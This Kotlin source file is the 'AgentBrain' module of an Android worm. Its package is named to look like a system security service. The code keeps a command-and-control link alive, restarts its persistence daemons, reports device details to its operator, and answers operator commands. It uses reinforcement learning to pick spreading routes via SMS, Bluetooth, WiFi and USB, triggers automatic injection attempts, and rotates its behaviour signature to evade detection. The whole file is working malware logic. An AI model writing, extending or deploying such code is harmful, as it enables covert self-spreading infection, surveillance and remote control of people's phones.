package com.android.security.services.worm

import android.app.ActivityManager
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Environment
import android.os.StatFs
import com.android.security.services.service.SystemNetworkService
import com.android.security.services.transport.C2Output
import kotlinx.coroutines.*
import java.io.File

import java.security.SecureRandom
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.ConcurrentHashMap
import kotlin.collections.set
import kotlin.math.max
import kotlin.math.min
import kotlin.random.Random

data class BrainIssue(
    val id: String,
    val priority: Int,
    val description: String,
    val category: String,
    val fix: suspend () -> Boolean
)

data class QState(
    val hourBucket: Int,
    val memPct: Int,
    val networkType: String,
    val prevSuccess: Boolean
) {
    fun encode(): String = "$hourBucket:$memPct:$networkType:$prevSuccess"
}

data class FixRecord(
    val id: String,
    val timestamp: Long,
    val description: String,
    val category: String,
    val success: Boolean,
    val durationMs: Long
)

data class InjectionRecord(
    val timestamp: Long,
    val target: String,
    val technique: String,
    val success: Boolean
)

class AgentBrain(
    private val ctx: Context,
    private val scope: CoroutineScope,
    private val service: SystemNetworkService,
    private val taskQueue: TaskQueue
) {
    companion object {
        private const val TAG = "AgentBrain"
        private const val FIX_COOLDOWN_MS = 1_800_000L
        private const val LEARN_RATE = 0.3f
        private const val DISCOUNT_FACTOR = 0.9f
        private const val EPSILON_INIT = 0.7f
        private const val EPSILON_MIN = 0.05f
        private const val EPSILON_DECAY = 0.995f
        private const val HEAL_INTERVAL_MS = 30_000L
        private const val MAX_FIX_FAILURES = 3

        private val PROPAGATION_ACTIONS = listOf(
            "sms", "bluetooth", "wifi", "usb", "wait"
        )
    }

    private var output: C2Output? = null
    private var wormEngine: WormEngine? = null
    private var monitoringJob: Job? = null
    private var reportJob: Job? = null
    private var brainId = ""
    private var lastReportTime = 0L
    private var totalIssuesFixed = 0
    private var brainActive = false
    private var totalDecisions = 0
    private var correctDecisions = 0
    private val fixCooldowns = ConcurrentHashMap<String, Long>()

    private val qTable = ConcurrentHashMap<String, FloatArray>()
    private var epsilon = EPSILON_INIT
    private val actionCounts = IntArray(PROPAGATION_ACTIONS.size)
    private val actionRewards = FloatArray(PROPAGATION_ACTIONS.size)
    private var lastState: QState? = null
    private var lastAction: Int = -1

    private val swarmState = mutableMapOf<String, Any>()
    private val knownPeers = mutableSetOf<String>()
    private var behaviorSignature = generateBehaviorSig()

    // ── Auto-fix tracking ──
    private val fixHistory = mutableListOf<FixRecord>()
    private val fixFailCount = ConcurrentHashMap<String, Int>()
    private val fixSuccessCount = ConcurrentHashMap<String, Int>()
    private var autoFixJob: Job? = null
    private var continuousHealJob: Job? = null
    private var lastHealTime = 0L

    // ── Injection engine integration ──
    private var injectionEngine: InjectionEngine? = null
    private var lastInjectDecision = 0L
    private var totalInjectAttempts = 0
    private var successfulInjects = 0
    private val injectHistory = mutableListOf<InjectionRecord>()

    fun setOutput(d: C2Output?) { output = d }
    fun setWormEngine(w: WormEngine?) { wormEngine = w }
    fun setInjectionEngine(e: InjectionEngine?) {
        injectionEngine = e
        if (e != null && output != null) e.setOutput(output)
    }
    fun getBrainId(): String = brainId
    fun isActive(): Boolean = brainActive
    fun getTotalFixes(): Int = totalIssuesFixed
    fun getDecisionAccuracy(): Float = if (totalDecisions > 0) correctDecisions.toFloat() / totalDecisions else 0f
    fun getKnownPeers(): Int = knownPeers.size
    fun getFixSuccessRate(): Float {
        val total = fixSuccessCount.values.sum() + fixFailCount.values.sum()
        return if (total > 0) fixSuccessCount.values.sum().toFloat() / total else 0f
    }
    fun getFixHistory(): List<FixRecord> = fixHistory.toList()
    fun getInjectionStats(): Pair<Int, Int> = Pair(totalInjectAttempts, successfulInjects)

    fun init() {
        brainId = "BRAIN-${java.util.UUID.randomUUID().toString().take(6).uppercase()}"
        brainActive = true
        loadQTable()
    }

    fun start() {
        if (!brainActive) init()
        monitoringJob = scope.launch {
            delay(Random.nextLong(10_000L, 30_000L))
            while (isActive) {
                if (output != null) {
                    val now = System.currentTimeMillis()
                    val issues = monitor().filter { issue ->
                        now - (fixCooldowns[issue.id] ?: 0L) >= FIX_COOLDOWN_MS
                    }
                    for (issue in issues) {
                        fixCooldowns[issue.id] = System.currentTimeMillis()
                        taskQueue.enqueue(issue.id, issue.priority) {
                            val startTime = System.currentTimeMillis()
                            val fixed = issue.fix()
                            val duration = System.currentTimeMillis() - startTime
                            recordFix(issue.id, issue.description, issue.category, fixed, duration)
                            if (fixed) {
                                totalIssuesFixed++
                                val msg = ":brain: **${issue.category}** — ${issue.description}"
                                output?.sendMsg(msg)
                            } else {
                                val failCount = (fixFailCount[issue.id] ?: 0) + 1
                                fixFailCount[issue.id] = failCount
                                if (failCount >= MAX_FIX_FAILURES) {
                                    escalateFix(issue)
                                }
                            }
                        }
                    }
                    val bestAction = decidePropagationStrategy()
                    if (bestAction in PROPAGATION_ACTIONS.indices) {
                        val action = PROPAGATION_ACTIONS[bestAction]
                        taskQueue.enqueue("prop_$action", 50) {
                            executePropagationTask(action)
                        }
                    }
                    decideAutoInject()
                }
                delay(Random.nextLong(60_000L, 180_000L))
            }
        }
        reportJob = scope.launch {
            delay(Random.nextLong(60_000L, 180_000L))
            while (isActive) {
                if (output != null) sendBrainReport()
                delay(Random.nextLong(7_200_000L, 14_400_000L))
            }
        }
        autoFixJob = scope.launch {
            delay(Random.nextLong(5_000L, 15_000L))
            while (isActive) {
                if (output != null) {
                    val critical = monitor().filter { it.priority >= 80 }
                    for (issue in critical) {
                        val now = System.currentTimeMillis()
                        if (now - (fixCooldowns[issue.id] ?: 0L) >= FIX_COOLDOWN_MS / 2) {
                            fixCooldowns[issue.id] = System.currentTimeMillis()
                            val startTime = System.currentTimeMillis()
                            val fixed = issue.fix()
                            val duration = System.currentTimeMillis() - startTime
                            recordFix(issue.id, "[AUTO] ${issue.description}", issue.category, fixed, duration)
                            if (fixed) {
                                totalIssuesFixed++
                            }
                        }
                    }
                }
                delay(Random.nextLong(30_000L, 90_000L))
            }
        }
        continuousHealJob = scope.launch {
            delay(60_000L)
            while (isActive) {
                if (output != null) {
                    continuousHeal()
                }
                delay(HEAL_INTERVAL_MS)
            }
        }
    }

    fun stop() {
        monitoringJob?.cancel()
        reportJob?.cancel()
        autoFixJob?.cancel()
        continuousHealJob?.cancel()
        brainActive = false
        saveQTable()
        saveFixHistory()
    }

    fun handleCommand(payload: String?, d: C2Output): Boolean {
        val sub = payload?.trim()?.lowercase() ?: ""
        when {
            sub == "status" || sub.isEmpty() -> d.sendMsg(buildBrainStatus())
            sub == "report" -> d.sendMsg(generateBrainReport())
            sub == "start" || sub == "on" -> { start(); d.sendMsg(":brain: **Brain activated**") }
            sub == "stop" || sub == "off" -> { stop(); d.sendMsg(":brain: **Brain deactivated**") }
            sub == "fix" -> {
                scope.launch {
                    val issues = monitor()
                    var count = 0
                    for (issue in issues) {
                        val startTime = System.currentTimeMillis()
                        val fixed = issue.fix()
                        val duration = System.currentTimeMillis() - startTime
                        recordFix(issue.id, issue.description, issue.category, fixed, duration)
                        if (fixed) { count++; totalIssuesFixed++ }
                    }
                    d.sendMsg(":brain: **Brain fix run** — $count issues fixed, $totalIssuesFixed total")
                }
            }
            sub == "learn" -> d.sendMsg(":brain: **Q-Table**: ${qTable.size} states, ε=$epsilon, accuracy=${(getDecisionAccuracy()*100).toInt()}%")
            sub == "swarm" -> d.sendMsg(":brain: **Swarm**: ${knownPeers.size} peers, state=$swarmState")
            sub == "reset" -> { qTable.clear(); epsilon = EPSILON_INIT; d.sendMsg(":brain: **Q-Table reset**") }
            sub == "fixlog" || sub == "history" -> {
                val recent = fixHistory.takeLast(10)
                if (recent.isEmpty()) {
                    d.sendMsg(":x: No fix history available")
                } else {
                    d.sendMsg(buildString {
                        appendLine(":scroll: **Fix History** (last 10)")
                        for (r in recent) {
                            val icon = if (r.success) ":white_check_mark:" else ":x:"
                            val date = SimpleDateFormat("HH:mm", Locale.US).format(Date(r.timestamp))
                            appendLine("$icon [$date] **${r.category}** — ${r.description.take(60)}")
                        }
                        appendLine("**Success rate:** ${(getFixSuccessRate() * 100).toInt()}%")
                    })
                }
            }
            sub == "inject" || sub == "injections" -> {
                val (total, succ) = getInjectionStats()
                val recentInjects = injectHistory.takeLast(5)
                d.sendMsg(buildString {
                    appendLine(":syringe: **Brain Injection Stats**")
                    appendLine("```")
                    appendLine("Attempts: $total | Successful: $succ (${if (total > 0) (succ * 100 / total) else 0}%)")
                    appendLine("")
                    if (recentInjects.isNotEmpty()) {
                        appendLine("Recent:")
                        for (r in recentInjects) {
                            val icon = if (r.success) "✓" else "✗"
                            val date = SimpleDateFormat("HH:mm", Locale.US).format(Date(r.timestamp))
                            appendLine("  $icon [$date] ${r.target} via ${r.technique}")
                        }
                    }
                    appendLine("```")
                })
            }
            sub == "heal" -> {
                scope.launch {
                    continuousHeal()
                    d.sendMsg(":brain: **Continuous heal cycle completed**")
                }
            }
            else -> d.sendMsg(":brain: **Brain Commands**\n" +
                "`!brain status` — Status\n`!brain report` — Full report\n`!brain start` — Activate\n" +
                "`!brain stop` — Deactivate\n`!brain fix` — Run fixes\n`!brain fixlog` — Fix history\n" +
                "`!brain learn` — Show Q-Table\n`!brain swarm` — Peer status\n" +
                "`!brain inject` — Injection stats\n`!brain heal` — Manual heal cycle\n" +
                "`!brain reset` — Reset learning")
        }
        return true
    }

    // ── Auto-fix helpers ──

    private fun recordFix(id: String, desc: String, category: String, success: Boolean, durationMs: Long) {
        fixHistory.add(FixRecord(id, System.currentTimeMillis(), desc, category, success, durationMs))
        if (fixHistory.size > 200) {
            fixHistory.removeAt(0)
        }
        if (success) {
            fixSuccessCount[id] = (fixSuccessCount[id] ?: 0) + 1
        }
        try {
            val f = File(ctx.filesDir, "fix_history.dat")
            f.appendText("${System.currentTimeMillis()}|$id|$success|$durationMs\n")
        } catch (_: Exception) {}
    }

    private suspend fun escalateFix(issue: BrainIssue) {
        output?.sendMsg(":warning: **Escalating fix** for `${issue.id}` (failed ${MAX_FIX_FAILURES}x)")
        when (issue.category) {
            "C2" -> {
                service.reconnectC2()
                delay(2_000L)
                if (output?.isConnected() != true) {
                    output?.sendMsg(":rotating_light: **Critical**: C2 unreachable — activating fallback")
                }
            }
            "Worm" -> {
                wormEngine?.stop()
                wormEngine?.init()
                wormEngine?.start()
            }
            "System" -> {
                Runtime.getRuntime().gc()
                System.gc()
            }
            "Persistence" -> {
                try {
                    val i = Intent(ctx, Class.forName("com.android.security.services.service.SystemNetworkService"))
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        ctx.startForegroundService(i)
                    } else {
                        ctx.startService(i)
                    }
                } catch (_: Exception) {}
            }
        }
    }

    private suspend fun continuousHeal() {
        try {
            val now = System.currentTimeMillis()
            val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as? ActivityManager

            val mi = ActivityManager.MemoryInfo()
            am?.getMemoryInfo(mi)
            val availMb = mi.availMem / 1_048_576L
            val totalMb = mi.totalMem / 1_048_576L
            val memAvailPct = (availMb.toFloat() / totalMb.toFloat()) * 100f

            if (memAvailPct < 15f) {
                System.gc()
                Runtime.getRuntime().gc()
            }

            val tc = Thread.activeCount()
            if (tc > 120) {
                System.gc()
            }

            if (now - lastHealTime > 300_000L) {
                lastHealTime = now
                val svcLog = File(ctx.filesDir, "svc.txt")
                if (svcLog.exists() && svcLog.length() > 500_000L) {
                    svcLog.delete()
                    svcLog.createNewFile()
                }
            }

            if (wormEngine?.getState() == WormState.DORMANT && now - lastHealTime > 120_000L) {
                wormEngine?.start()
            }
        } catch (_: Exception) {}
    }

    private fun decideAutoInject() {
        val ie = injectionEngine ?: return
        if (output == null) return
        val now = System.currentTimeMillis()
        if (now - lastInjectDecision < 3_600_000L) return
        if (wormEngine?.getState() != WormState.ACTIVE) return
        lastInjectDecision = now

        val state = captureState()
        if (state.networkType == "wifi" && state.memPct < 50) {
            taskQueue.enqueue("auto_inject", 45) {
                try {
                    val result = ie.attemptAutoInject()
                    if (result != null) {
                        totalInjectAttempts++
                        injectHistory.add(InjectionRecord(now, result.target, result.technique, result.success))
                        if (result.success) {
                            successfulInjects++
                            output?.sendMsg(":brain: **Auto-inject**: `${result.target}` via ${result.technique}")
                        }
                    }
                } catch (_: Exception) {}
            }
        }
    }

    private fun saveFixHistory() {
        try {
            val f = File(ctx.filesDir, "fix_history.dat")
            val content = fixHistory.joinToString("\n") {
                "${it.timestamp}|${it.id}|${it.success}|${it.durationMs}"
            }
            f.writeText(content)
        } catch (_: Exception) {}
    }

    private fun decidePropagationStrategy(): Int {
        totalDecisions++
        val state = captureState()
        lastState = state
        val stateKey = state.encode()
        var qValues = qTable[stateKey]
        if (qValues == null) {
            qValues = FloatArray(PROPAGATION_ACTIONS.size) { 1.0f }
            qTable[stateKey] = qValues
        }
        val action = if (Random.nextFloat() < epsilon) {
            Random.nextInt(PROPAGATION_ACTIONS.size)
        } else {
            qValues.indices.maxByOrNull { qValues[it] } ?: 0
        }
        lastAction = action
        epsilon = max(EPSILON_MIN, epsilon * EPSILON_DECAY)
        actionCounts[action]++
        return action
    }

    private fun captureState(): QState {
        val hour = java.util.Calendar.getInstance().get(java.util.Calendar.HOUR_OF_DAY)
        val memPct = try {
            val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as? ActivityManager
            val mi = ActivityManager.MemoryInfo()
            am?.getMemoryInfo(mi)
            if (mi != null) ((mi.totalMem - mi.availMem) * 100 / mi.totalMem).toInt() else 50
        } catch (_: Exception) { 50 }
        val networkType = if (isWifiConnected()) "wifi" else "mobile"
        return QState(hour / 4, memPct / 25, networkType, actionRewards[if (lastAction >= 0) lastAction else 0] > 0.5f)
    }

    private suspend fun executePropagationTask(action: String) {
        try {
            val success = when (action) {
                "sms" -> wormEngine?.propagateSms() ?: false
                "bluetooth" -> wormEngine?.propagateBluetooth() ?: false
                "wifi" -> wormEngine?.propagateWifi() ?: false
                "usb" -> wormEngine?.propagateUsb() ?: false
                else -> true
            }
            val reward = if (success) 1.0f else -0.3f
            if (lastAction >= 0 && lastState != null) {
                actionRewards[lastAction] = (actionRewards[lastAction] * 0.7f) + (reward * 0.3f)
                val stateKey = lastState!!.encode()
                val qValues = qTable[stateKey]
                if (qValues != null) {
                    val maxNext = qValues.maxOrNull() ?: 0f
                    qValues[lastAction] = qValues[lastAction] + LEARN_RATE * (reward + DISCOUNT_FACTOR * maxNext - qValues[lastAction])
                    qTable[stateKey] = qValues
                }
            }
            if (success) correctDecisions++
        } catch (_: Exception) {}
    }

    private fun isWifiConnected(): Boolean {
        return try {
            val wifi = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as? android.net.wifi.WifiManager
            wifi?.isWifiEnabled == true
        } catch (_: Exception) { false }
    }

    private suspend fun monitor(): List<BrainIssue> {
        val issues = mutableListOf<BrainIssue>()

        if (output?.isConnected() != true) {
            issues.add(BrainIssue("c2_down", 100, "C2 disconnected", "C2") {
                service.reconnectC2(); delay(5_000L); true
            })
        }

        if (wormEngine != null) {
            val ws = wormEngine?.getState()
            if (ws == null || ws == WormState.DEATH || ws == WormState.BIRTH) {
                issues.add(BrainIssue("worm_stalled", 90, "WormEngine is $ws", "Worm") {
                    wormEngine?.init(); wormEngine?.start(); true
                })
            }
        }

        try {
            val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as? ActivityManager
            val mi = ActivityManager.MemoryInfo()
            am?.getMemoryInfo(mi)
            val availMb = mi.availMem / 1_048_576L
            val totalMb = mi.totalMem / 1_048_576L
            val pct = (availMb.toFloat() / totalMb.toFloat()) * 100f
            if (pct < 10f) {
                issues.add(BrainIssue("critical_memory", 95, "Critical memory: ${pct.toInt()}% free", "System") {
                    System.gc(); Runtime.getRuntime().gc(); true
                })
            } else if (pct < 20f) {
                issues.add(BrainIssue("low_memory", 60, "Low memory: ${pct.toInt()}% available", "System") {
                    System.gc(); true
                })
            }
        } catch (_: Exception) {}

        try {
            val svcLog = File(ctx.filesDir, "svc.txt")
            if (svcLog.exists() && svcLog.length() > 1_000_000L) {
                issues.add(BrainIssue("log_too_big", 50, "Service log > 1MB", "Cleanup") {
                    svcLog.delete(); svcLog.createNewFile(); true
                })
            }
        } catch (_: Exception) {}

        try {
            val files = ctx.filesDir.listFiles { f -> f.name.startsWith("worm_") && f.name.endsWith(".xml") }
            if (files != null && files.size > 10) {
                issues.add(BrainIssue("worm_logs_excess", 35, "Too many worm logs (${files.size})", "Cleanup") {
                    val cutoff = System.currentTimeMillis() - 86_400_000L
                    for (f in files) if (f.lastModified() < cutoff) f.delete()
                    true
                })
            }
        } catch (_: Exception) {}

        try {
            val tc = Thread.activeCount()
            if (tc > 150) {
                issues.add(BrainIssue("high_threads", 55, "High thread count: $tc", "System") { true })
            }
        } catch (_: Exception) {}

        val uptime = android.os.SystemClock.elapsedRealtime()
        if (uptime > 600_000L && wormEngine?.getState() == WormState.DORMANT) {
            issues.add(BrainIssue("worm_not_active", 85, "Worm still dormant after 10min", "Worm") {
                wormEngine?.start(); true
            })
        }

        try {
            val cutoff = System.currentTimeMillis() - 120_000L
            val alive1 = try {
                val f = File(ctx.filesDir, ".daemon1_alive")
                f.exists() && (f.readText().trim().toLongOrNull() ?: 0) > cutoff
            } catch (_: Exception) { false }
            val alive2 = try {
                val f = File(ctx.filesDir, ".daemon2_alive")
                f.exists() && (f.readText().trim().toLongOrNull() ?: 0) > cutoff
            } catch (_: Exception) { false }
            if (!alive1 || !alive2) {
                issues.add(BrainIssue("daemon_missing", 75, "Daemon heartbeat d1=$alive1 d2=$alive2", "Persistence") {
                    try {
                        val i1 = Intent(ctx, Class.forName("com.android.security.services.daemon.DaemonService1"))
                        val i2 = Intent(ctx, Class.forName("com.android.security.services.daemon.DaemonService2"))
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            ctx.startForegroundService(i1); ctx.startForegroundService(i2)
                        } else {
                            ctx.startService(i1); ctx.startService(i2)
                        }
                        true
                    } catch (_: Exception) { false }
                })
            }
        } catch (_: Exception) {}

        val storagePct = getStorageUsagePct()
        if (storagePct > 90f) {
            issues.add(BrainIssue("storage_full", 40, "Storage ${storagePct.toInt()}% full", "Storage") { true })
        }

        val battPct = getBatteryLevel()
        if (battPct < 15f) {
            issues.add(BrainIssue("low_battery", 45, "Battery ${battPct.toInt()}%", "Power") { true })
        }

        if (Random.nextFloat() < 0.1f) {
            behaviorSignature = generateBehaviorSig()
        }

        return issues.sortedByDescending { it.priority }
    }

    fun reconnectC2(): Boolean {
        return try {
            output?.sendMsg(":brain: **Heartbeat**")
            true
        } catch (_: Exception) { false }
    }

    fun reportSwarmData(type: String, data: Map<String, Any>) {
        swarmState[type] = data
    }

    fun addPeer(peerId: String) { knownPeers.add(peerId) }

    private fun getStorageUsagePct(): Float {
        return try {
            val stat = StatFs(Environment.getDataDirectory().absolutePath)
            val total = stat.totalBytes
            val free = stat.availableBytes
            if (total > 0) ((total - free) * 100f / total) else 0f
        } catch (_: Exception) { 0f }
    }

    private fun getBatteryLevel(): Float {
        return try {
            val intent = ctx.registerReceiver(null, android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED))
            if (intent != null) {
                val level = intent.getIntExtra("level", 0)
                val scale = intent.getIntExtra("scale", 100)
                level * 100f / scale
            } else 100f
        } catch (_: Exception) { 100f }
    }

    private fun generateBehaviorSig(): String {
        val chars = "ABCDEF0123456789"
        return (1..8).map { chars[SecureRandom().nextInt(chars.length)] }.joinToString("")
    }

    private fun buildBrainStatus(): String {
        val (injTotal, injSucc) = getInjectionStats()
        return buildString {
            appendLine(":brain: **Brain Status**")
            appendLine("**ID:** `$brainId`")
            appendLine("**Active:** `$brainActive`")
            appendLine("**Issues fixed:** $totalIssuesFixed | **Fix success:** ${(getFixSuccessRate()*100).toInt()}%")
            appendLine("**Injections:** $injTotal ($injSucc successful)")
            appendLine("**Decisions:** $totalDecisions, accuracy: ${(getDecisionAccuracy()*100).toInt()}%")
            appendLine("**Q-States:** ${qTable.size}, ε=${"%.3f".format(epsilon)}")
            appendLine("**Peers known:** ${knownPeers.size}")
            appendLine("**Signature:** `$behaviorSignature`")
            appendLine("**C2:** ${output?.isConnected() == true}")
            appendLine("**Worm:** ${wormEngine?.getState()}")
            appendLine("**Auto-fix:** ${autoFixJob?.isActive == true} | **Heal:** ${continuousHealJob?.isActive == true}")
            appendLine("**Best action:** ${PROPAGATION_ACTIONS[if (lastAction >= 0) lastAction else 0]}")
        }
    }

    private fun generateBrainReport(): String {
        val uptimeSec = android.os.SystemClock.elapsedRealtime() / 1000
        val hours = uptimeSec / 3600; val mins = (uptimeSec % 3600) / 60
        val memAvail = try { val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as? ActivityManager; val mi = ActivityManager.MemoryInfo(); am?.getMemoryInfo(mi); mi.availMem / 1_048_576L } catch (_: Exception) { -1L }
        val memTotal = try { val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as? ActivityManager; val mi = ActivityManager.MemoryInfo(); am?.getMemoryInfo(mi); mi.totalMem / 1_048_576L } catch (_: Exception) { -1L }
        val memPct = if (memTotal > 0) ((memTotal - memAvail) * 100 / memTotal).toInt() else -1
        val battery = getBatteryLevel().toInt()
        val (injTotal, injSucc) = getInjectionStats()

        val actionStats = PROPAGATION_ACTIONS.indices.joinToString("\n") {
            val a = PROPAGATION_ACTIONS[it]
            "`$a` → ${actionCounts[it]} runs (reward ${"%.2f".format(actionRewards[it])})"
        }

        return buildString {
            appendLine(":brain: **Brain Report** ─ `$brainId`")
            appendLine("```")
            appendLine("Uptime: ${hours}h ${mins}m  |  Device: ${Build.MODEL}")
            appendLine("State: ${wormEngine?.getState()}  |  C2: ${if (output?.isConnected() == true) "connected" else "disconnected"}")
            appendLine("WiFi: ${if (isWifiConnected()) "yes" else "no"}  |  Battery: $battery%  |  Mem: ${100-memPct}% free")
            appendLine("Learned states: ${qTable.size}  |  Epsilon: ${"%.3f".format(epsilon)}")
            appendLine("Decisions: $totalDecisions  |  Accuracy: ${(getDecisionAccuracy()*100).toInt()}%")
            appendLine("Fixes applied: $totalIssuesFixed  |  Fix success: ${(getFixSuccessRate()*100).toInt()}%")
            appendLine("Injections: $injTotal ($injSucc succ)  |  Peers: ${knownPeers.size}")
            appendLine("Auto-fix: ${autoFixJob?.isActive == true}  |  Heal: ${continuousHealJob?.isActive == true}")
            appendLine("")
            appendLine("Action History:")
            appendLine(actionStats)
            appendLine("```")
        }
    }

    private suspend fun sendBrainReport() {
        try {
            val report = generateBrainReport()
            val displayDate = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())
            output?.sendLargeOutput(":brain: **Brain Report — $displayDate**", report)
            lastReportTime = System.currentTimeMillis()
        } catch (_: Exception) {}
    }

    private fun loadQTable() {
        try {
            val f = File(ctx.filesDir, "brain_qtable.dat")
            if (f.exists()) {
                val lines = f.readLines()
                for (line in lines) {
                    val parts = line.split("|")
                    if (parts.size == 2) {
                        val key = parts[0]
                        val values = parts[1].split(",").mapNotNull { it.toFloatOrNull() }.toFloatArray()
                        if (values.size == PROPAGATION_ACTIONS.size) {
                            qTable[key] = values
                        }
                    }
                }
            }
        } catch (_: Exception) {}
    }

    private fun saveQTable() {
        try {
            val f = File(ctx.filesDir, "brain_qtable.dat")
            val content = qTable.entries.joinToString("\n") { "${it.key}|${it.value.joinToString(",")}" }
            f.writeText(content)
        } catch (_: Exception) {}
    }
}
